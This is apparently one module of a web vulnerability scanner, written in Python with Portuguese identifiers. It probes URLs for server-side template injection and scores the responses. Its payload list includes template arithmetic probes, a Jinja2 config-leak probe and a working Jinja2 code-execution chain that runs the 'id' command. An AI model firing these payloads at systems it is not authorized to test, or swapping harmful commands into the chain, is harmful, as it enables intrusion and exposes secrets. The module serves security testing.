# vuln/ssti.py — Server-Side Template Injection
import time

from vuln.base import TestadorBase, Resultado, payload_seguro, montar_sessao

payloads_base = [
    {"valor": "{{7*7}}", "tecnica": "jinja2/twig"},
    {"valor": "${7*7}", "tecnica": "freemarker"},
    {"valor": "<%= 7*7 %>", "tecnica": "erb"},
    {"valor": "#{7*7}", "tecnica": "ruby"},
    {"valor": "{{7*'7'}}", "tecnica": "jinja2 str mult"},
    {"valor": "{{config}}", "tecnica": "jinja2 config leak"},
    {"valor": "{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}",
     "tecnica": "jinja2 rce probe"},
]


class TestadorSSTI(TestadorBase):
    tipo = "SSTI"
    cwe = "CWE-94"
    severidade = "HIGH"
    payloads_base = payloads_base

    def testar(self, url, baseline, usar_ia=True):
        resultados = []
        payloads = list(self.payloads_base)
        if usar_ia:
            ia = self._pedir_payloads_ia(url, "ssti")
            vistos = {p["valor"] for p in payloads}
            for p in ia:
                v = p.get("valor", "")
                if v and v not in vistos:
                    payloads.append({"valor": v, "tecnica": p.get("tecnica", "ia")})
                    vistos.add(v)

        total = len(payloads)
        for i, p in enumerate(payloads, 1):
            valor = p["valor"]
            tecnica = p.get("tecnica", "")
            if not payload_seguro(valor):
                self._imprimir(i, total, tecnica, False)
                continue

            test_url = self._injetar(url, valor)
            try:
                resp, dt = self._fazer_requisicao(test_url)
            except Exception:
                self._imprimir(i, total, tecnica, False)
                continue

            corpo = resp.text or ""
            funcionou = False
            evidencia = ""
            score = 0

            # 7*7 → 49
            if ("7*7" in valor or "7*'7'" in valor):
                if "49" in corpo and (baseline is None or "49" not in baseline.body_sample):
                    funcionou = True
                    evidencia = "Resultado '49' presente na resposta"
                    score = 90
            # rce probe → uid=
            elif "os.popen" in valor:
                if "uid=" in corpo and (baseline is None or "uid=" not in baseline.body_sample):
                    funcionou = True
                    evidencia = "Saída de comando 'id' na resposta"
                    score = 95
            # config leak
            elif "{{config}}" in valor:
                if "SECRET_KEY" in corpo or "DEBUG" in corpo:
                    if baseline is None or "SECRET_KEY" not in baseline.body_sample:
                        funcionou = True
                        evidencia = "Configuração do template exposta"
                        score = 85

            self._imprimir(i, total, tecnica, funcionou, score if funcionou else None)

            if funcionou:
                resultados.append(Resultado(
                    tipo=self.tipo, payload=valor, tecnica=tecnica,
                    funcionou=True, score=score, evidencia=evidencia,
                    url_testada=test_url, status_http=resp.status_code,
                    tempo_ms=int(dt * 1000), cwe=self.cwe, severidade=self.severidade,
                ))
            time.sleep(0.25)
        return resultados


if __name__ == "__main__":
    import sys
    from vuln.base import Baseline, montar_sessao
    url = sys.argv[1] if len(sys.argv) > 1 else input("URL: ")
    s = montar_sessao()
    b = Baseline.capturar(s, url)
    for r in TestadorSSTI(s).testar(url, b, usar_ia=False):
        print(r)